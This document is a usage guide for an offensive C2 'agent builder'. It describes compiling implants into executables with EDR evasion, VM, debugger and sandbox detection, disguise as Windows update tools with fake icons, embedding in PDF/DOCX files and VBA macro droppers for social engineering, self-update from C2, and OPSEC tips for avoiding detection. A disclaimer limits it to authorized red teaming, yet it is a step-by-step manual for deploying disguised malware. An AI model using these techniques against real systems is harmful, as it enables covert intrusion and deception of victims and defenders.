# Agent Builder Guide

Complete guide to building standalone, obfuscated agents for Windows, Linux, and macOS.

## 🎯 Overview

The AptSheet Agent Builder compiles Python agents into standalone executables with:
- ✅ **No Python required** on target machines
- ✅ **Advanced obfuscation** to evade EDR detection
- ✅ **Cross-platform** support (Windows, Linux, macOS)
- ✅ **Self-update capability** for compiled binaries
- ✅ **Document embedding** (PDF/DOCX)
- ✅ **Web UI & CLI** interfaces

---

## 📦 Installation

### Required Dependencies

```bash
# Core builder dependencies
pip install pyinstaller

# Document embedding (optional)
pip install PyPDF2 python-docx

# Or install everything
pip install -r requirements.txt
```

### Optional: UPX Compression

For smaller binaries, install UPX:

```bash
# macOS
brew install upx

# Ubuntu/Debian
sudo apt-get install upx

# Windows
# Download from https://upx.github.io/
```

---

## 🔨 Building Agents

### Method 1: Web UI (Easiest)

1. **Start Web UI:**
   ```bash
   python server/web_ui.py
   ```

2. **Navigate to Builder:**
   - Open: http://127.0.0.1:5000/builder
   - Select platform, obfuscation level, and options
   - Click "Build Agent"
   - Download from the builds list

### Method 2: CLI (Recommended for Production)

```bash
# Basic build (current platform)
python builder/build_cli.py build --master-sheet YOUR_SHEET_ID

# Build for specific platform
python builder/build_cli.py build \
  --platform windows \
  --obfuscation 3 \
  --master-sheet YOUR_SHEET_ID \
  --name sysupdate \
  --stealth

# Build for all platforms
python builder/build_cli.py build \
  --all-platforms \
  --master-sheet YOUR_SHEET_ID \
  --obfuscation 2

# List built agents
python builder/build_cli.py list
```

### Method 3: Python API

```python
from builder.compiler import AgentBuilder, StealthyBuilder

# Configuration
config = {
    'master_sheet_id': 'YOUR_SHEET_ID',
    'obfuscation_level': 2,  # 1-3
    'name': 'agent',
    'add_upx': True,
    'stealth_mode': False,
}

# Build
builder = AgentBuilder(config)
result = builder.build(platform='windows', arch='x64')

if result['success']:
    print(f"Built: {result['output_file']}")
    print(f"Size: {result['size_mb']:.2f} MB")
    print(f"SHA256: {result['sha256']}")
```

---

## 🔐 Obfuscation Levels

### Level 1: Basic (Fast)
- Simple compression and encoding
- Quick compilation (~30 seconds)
- Minimal EDR evasion
- **Use for:** Testing, development

### Level 2: Medium (Recommended)
- XOR encryption + compression
- Multi-layer encoding
- Good balance of speed and stealth
- Compilation time: ~1 minute
- **Use for:** Production deployments

### Level 3: Maximum (Stealthy)
- Multi-stage decryption
- Runtime anti-analysis checks
- VM/debugger detection
- Compilation time: ~2 minutes
- **Use for:** High-security environments, red team ops

---

## 🎯 Build Options

### Platform Targets

```bash
--platform windows   # Windows executable (.exe)
--platform linux     # Linux ELF binary
--platform darwin    # macOS Mach-O binary
--platform current   # Auto-detect current platform
```

### Architecture

```bash
--arch x64   # 64-bit (default, recommended)
--arch x86   # 32-bit (legacy support)
```

### Stealth Mode

```bash
--stealth   # Enables maximum obfuscation + anti-analysis
```

Features when enabled:
- VM detection (VirtualBox, VMware, Docker)
- Debugger detection
- Sleep evasion (sandbox acceleration detection)
- Windowed mode (no console)

### Binary Name

```bash
--name sysupdate       # Disguised as system tool
--name agent           # Generic name
--name WindowsUpdate   # Blend with legitimate software
```

**Tip:** Use innocuous names that look like legitimate software

---

## 📄 Document Embedding

Hide agents inside PDF or DOCX files for social engineering scenarios.

### Embed in PDF

```bash
python builder/build_cli.py embed pdf \
  agent.exe \
  report_template.pdf \
  --output infected_report.pdf
```

### Embed in DOCX

```bash
python builder/build_cli.py embed docx \
  agent.exe \
  document_template.docx \
  --output infected_document.docx
```

### Extract from Document

```python
from builder.embedders import DocxEmbedder

embedder = DocxEmbedder()
embedder.extract('infected_document.docx', 'extracted_agent.exe')
```

### VBA Macro Dropper

```python
from builder.embedders import MacroDropper

# Generate VBA macro
MacroDropper.create_dropper_docx('agent.exe', 'dropper.docm')

# Manually add macro to Word document via VBA editor
```

---

## 🔄 Self-Update for Compiled Binaries

Compiled agents can self-update from C2 without Python installed.

### How It Works

1. C2 creates `binary_update` task with new executable
2. Agent downloads new binary
3. Agent creates backup of current binary
4. Agent launches updater script
5. Agent exits
6. Updater replaces binary
7. Updater restarts agent with new version

### Trigger Update from C2

```python
import base64
import hashlib

# Read new agent binary
with open('agent_new.exe', 'rb') as f:
    new_binary = f.read()

# Calculate hash
binary_hash = hashlib.sha256(new_binary).hexdigest()

# Encode
encoded = base64.b64encode(new_binary).decode()

# Create task
# Command: binary_update
# Args: <hash>|<base64_binary>
args = f"{binary_hash}|{encoded}"

# Via CLI
python server/cli.py task <agent_id> binary_update "{args}"

# Via Web UI API
curl -X POST http://127.0.0.1:5000/api/task/create \
  -H "Content-Type: application/json" \
  -d '{
    "agent_id": "abc123",
    "command": "binary_update",
    "args": "'"$args"'"
  }'
```

### Manual Update

```python
from builder.self_update_standalone import StandaloneSelfUpdater

updater = StandaloneSelfUpdater()

# Download new binary
with open('agent_new.exe', 'rb') as f:
    new_binary = f.read()

updater.download_update(new_binary, expected_hash='...')
updater.apply_update('/tmp/aptsheet_update/agent_update')
# Agent will exit and restart automatically
```

---

## 🛠️ Build Output

### Directory Structure

```
build_output/
├── dist/                    # Compiled binaries
│   ├── agent_windows_x64_20260605_123456.exe
│   ├── agent_windows_x64_20260605_123456.json  # Metadata
│   ├── agent_linux_x64_20260605_123457
│   └── agent_darwin_x64_20260605_123458
├── work/                    # PyInstaller work files
└── spec/                    # PyInstaller spec files
```

### Metadata File

Each build includes a `.json` metadata file:

```json
{
  "success": true,
  "output_file": "build_output/dist/agent_windows_x64.exe",
  "platform": "windows",
  "arch": "x64",
  "size": 15728640,
  "size_mb": 15.0,
  "sha256": "a1b2c3d4...",
  "build_time": "2026-06-05T12:34:56",
  "config": {
    "obfuscation_level": 2,
    "stealth_mode": true
  }
}
```

---

## 📊 Build Sizes

Typical compiled agent sizes:

| Platform | Obfuscation | Size (Compressed) | Size (Uncompressed) |
|----------|-------------|-------------------|---------------------|
| Windows  | Level 1     | ~12 MB            | ~20 MB              |
| Windows  | Level 2     | ~15 MB            | ~25 MB              |
| Windows  | Level 3     | ~18 MB            | ~30 MB              |
| Linux    | Level 2     | ~14 MB            | ~23 MB              |
| macOS    | Level 2     | ~16 MB            | ~26 MB              |

**Note:** Sizes include Python runtime and all dependencies

---

## 🎨 Custom Icons (Windows)

Make agents look like legitimate software:

```bash
# Create or download .ico file
# Then build with icon:
python builder/build_cli.py build \
  --platform windows \
  --icon custom_icon.ico \
  --name WindowsUpdate \
  --master-sheet YOUR_SHEET_ID
```

**Icon sources:**
- Create from images: https://icoconvert.com/
- Download icons: https://iconarchive.com/

---

## 🔍 Testing Built Agents

### 1. Verify Build

```bash
# Check file exists and size
ls -lh build_output/dist/

# Verify hash
sha256sum agent.exe

# Check executable permissions (Unix)
chmod +x agent
```

### 2. Test in Sandbox

```bash
# Windows Sandbox
# Linux VM (VMware/VirtualBox)
# macOS clean VM

# Run agent
./agent

# Check connection to C2
python server/cli.py list
```

### 3. AV/EDR Testing

⚠️ **Test responsibly:**
- Only test in authorized environments
- Use isolated VMs
- Don't upload to VirusTotal (signatures will be shared)

```bash
# Local AV scan (if authorized)
# Windows Defender
# Linux ClamAV
# macOS XProtect
```

---

## 🚨 Detection Considerations

### What Gets Detected

1. **Signatures:** Known malicious code patterns
2. **Behavior:** Suspicious API calls, registry edits
3. **Heuristics:** Obfuscation patterns
4. **Network:** C2 communication patterns

### Evasion Strategies

✅ **Implemented:**
- Multi-layer obfuscation
- VM/sandbox detection
- Legitimate-looking names
- UPX compression

🔄 **Additional (Manual):**
- Code signing certificates
- Digital signatures
- Delayed execution
- Domain fronting
- Encrypted C2 channel

### Reality Check

⚠️ **No obfuscation is perfect**

Modern EDRs use:
- Machine learning
- Behavioral analysis
- Memory scanning
- Cloud-based threat intelligence

**Always test in isolated environments before deployment**

---

## 📝 Best Practices

### 1. Build Naming

```bash
# Good (blend in)
WindowsUpdate.exe
SystemService.exe
chrome_updater.exe

# Bad (obvious)
agent.exe
c2implant.exe
hackertool.exe
```

### 2. Build Versioning

```bash
# Keep build metadata
build_output/dist/agent_windows_20260605_v1.exe
build_output/dist/agent_windows_20260605_v1.json

# Track SHA256 hashes
echo "a1b2c3... agent_v1.exe" >> builds.txt
```

### 3. Update Strategy

```bash
# Test new builds before pushing updates
# Keep previous version as backup
# Monitor update success rate
# Have rollback plan
```

### 4. Operational Security

```bash
# Build on isolated system
# Use VPN/proxy for C2 traffic
# Rotate C2 infrastructure
# Clean build artifacts
# Don't reuse IOCs (hashes, names)
```

---

## 🐛 Troubleshooting

### "PyInstaller not found"

```bash
pip install pyinstaller
```

### "Module not found" during build

Add hidden imports:

```python
# Edit builder/compiler.py
hidden_imports = [
    'gspread',
    'your_missing_module',
]
```

### Build fails with "Permission denied"

```bash
# Clean previous build
rm -rf build_output/
```

### Agent won't run on target

```bash
# Check architecture matches
file agent.exe  # Should show correct arch

# Windows: Check for missing DLLs
# Use Dependency Walker

# Linux: Check for missing libs
ldd agent
```

### Binary too large

```bash
# Enable UPX
brew install upx  # macOS
apt-get install upx  # Linux

# Or reduce obfuscation level
--obfuscation 1
```

---

## 🔗 Cross-Platform Notes

### Windows

- ✅ Works on Windows 7+
- ✅ No admin rights required (default)
- ⚠️ Windows Defender may flag
- 💡 Consider code signing

### Linux

- ✅ Works on most distributions
- ✅ Portable (static build)
- ⚠️ May need `chmod +x`
- 💡 Test on target distro

### macOS

- ✅ Works on macOS 10.13+
- ⚠️ Gatekeeper may block unsigned binaries
- ⚠️ XProtect may scan
- 💡 Code signing recommended
- 💡 Test on same macOS version

---

## 📚 Additional Resources

- [PyInstaller Documentation](https://pyinstaller.org/)
- [UPX Compression](https://upx.github.io/)
- [Code Obfuscation Techniques](https://en.wikipedia.org/wiki/Obfuscation_(software))
- [EDR Evasion Research](https://www.offensive-security.com/)

---

## ⚠️ Legal & Ethical Use

**EDUCATIONAL AND AUTHORIZED USE ONLY**

- ✅ Authorized penetration testing
- ✅ Red team exercises with permission
- ✅ Security research in lab environments
- ❌ Unauthorized system access
- ❌ Malware distribution
- ❌ Privacy violations

**Always:**
- Get written authorization
- Test in isolated environments
- Follow responsible disclosure
- Comply with local laws
- Document all activities

---

## 🎯 Quick Reference

```bash
# Build for Windows with max stealth
python builder/build_cli.py build \
  --platform windows \
  --obfuscation 3 \
  --stealth \
  --name WindowsUpdate \
  --master-sheet YOUR_SHEET_ID

# Build for all platforms
python builder/build_cli.py build \
  --all-platforms \
  --obfuscation 2 \
  --master-sheet YOUR_SHEET_ID

# List builds
python builder/build_cli.py list

# Embed in document
python builder/build_cli.py embed docx agent.exe template.docx

# Start Web UI builder
python server/web_ui.py
# Navigate to: http://127.0.0.1:5000/builder
```

---

**Version:** 2.0  
**Last Updated:** 2026-06-05  
**Maintained by:** Matisse, Maria, Johannes
